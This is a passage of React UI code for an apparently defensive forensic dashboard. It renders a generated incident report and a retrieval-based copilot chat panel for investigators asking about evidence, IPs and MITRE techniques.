                  <p className="text-xs font-mono text-zinc-500">
                    Click &quot;Generate Forensic Report&quot; to synthesize an executive summary,
                    chain of custody, MITRE mapping, IOC summary, and remediation plan.
                  </p>
                ) : reportEdit ? (
                  <textarea
                    value={reportText}
                    onChange={(e) => setReportText(e.target.value)}
                    rows={18}
                    className="w-full rounded-lg border border-zinc-800 bg-zinc-900/70 p-3 font-mono text-xs text-zinc-200 focus:border-red-500/60 focus:outline-none"
                  />
                ) : (
                  <div className="space-y-2">
                    {reportSource && (
                      <div className="text-[10px] font-mono uppercase text-zinc-500">
                        Draft source: {reportSource}
                      </div>
                    )}
                    <pre className="rounded-lg border border-zinc-800 bg-zinc-900/50 p-4 font-mono text-xs text-zinc-200 whitespace-pre-wrap leading-relaxed max-h-[500px] overflow-auto">
                      {reportText}
                    </pre>
                  </div>
                )}
              </div>
            )}

            {lens === "copilot" && (
              <div className="flex flex-col h-[500px] gap-3">
                <div className="flex flex-wrap items-center justify-between gap-2 border-b border-zinc-800 pb-3">
                  <div>
                    <h2 className="text-xs font-semibold uppercase tracking-widest text-zinc-200">
                      Case RAG Forensic Copilot
                    </h2>
                    <p className="text-[11px] text-zinc-500">
                      Retrieves the highest-relevance evidence events and answers natural-language questions.
                    </p>
                  </div>
                  <div className="flex flex-wrap gap-1.5 text-[11px] font-mono">
                    {[
                      "What happened after login?",
                      "Which IPs are malicious?",
                      "Summarize lateral or exfiltration activity",
                    ].map((prompt) => (
                      <button
                        key={prompt}
                        onClick={() => askCopilot(prompt)}
                        className="px-2 py-0.5 rounded border border-zinc-800 hover:border-red-500/50 text-zinc-400 hover:text-red-200"
                      >
                        {prompt}
                      </button>
                    ))}
                  </div>
                </div>

                <div className="flex-1 overflow-auto space-y-3 pr-1">
                  {chatHistory.length === 0 ? (
                    <p className="text-xs font-mono text-zinc-500">
                      Ask any question about timestamps, users, IPs, MITRE techniques, or attack progression.
                    </p>
                  ) : (
                    chatHistory.map((msg, idx) => (
                      <div
                        key={idx}
                        className={`rounded-lg border p-3 text-xs space-y-2 ${
                          msg.role === "user"
                            ? "border-red-500/40 bg-red-500/10 text-red-100 ml-8"
                            : "border-zinc-800 bg-zinc-900/60 text-zinc-200 mr-8"
                        }`}
                      >
                        <div className="font-mono text-[10px] uppercase text-zinc-500">
                          {msg.role === "user" ? "Investigator" : "Red-Eye RAG Copilot"}
                        </div>
                        <div className="whitespace-pre-wrap font-mono leading-relaxed">
                          {msg.text}
                        </div>
                      </div>
                    ))
                  )}
                </div>

                <form
                  onSubmit={(e) => {
                    e.preventDefault();
                    askCopilot();
                  }}
                  className="flex gap-2 pt-2 border-t border-zinc-800"
                >
                  <input
                    value={chatInput}
                    onChange={(e) => setChatInput(e.target.value)}
                    placeholder="Ask a forensic question about the loaded evidence..."
                    className="flex-1 rounded-lg border border-zinc-800 bg-zinc-900/70 px-3 py-2 font-mono text-xs text-zinc-200 focus:border-red-500/60 focus:outline-none"
                  />
                  <button
                    type="submit"
                    disabled={chatLoading || !chatInput.trim()}
                    className="px-5 py-2 rounded-full text-xs font-semibold bg-red-600 hover:bg-red-500 text-white disabled:opacity-50"
                  >
                    {chatLoading ? "Querying..." : "Ask →"}
                  </button>
                </form>
              </div>
            )}
          </div>
        </section>
      )}
    </div>
  );
}
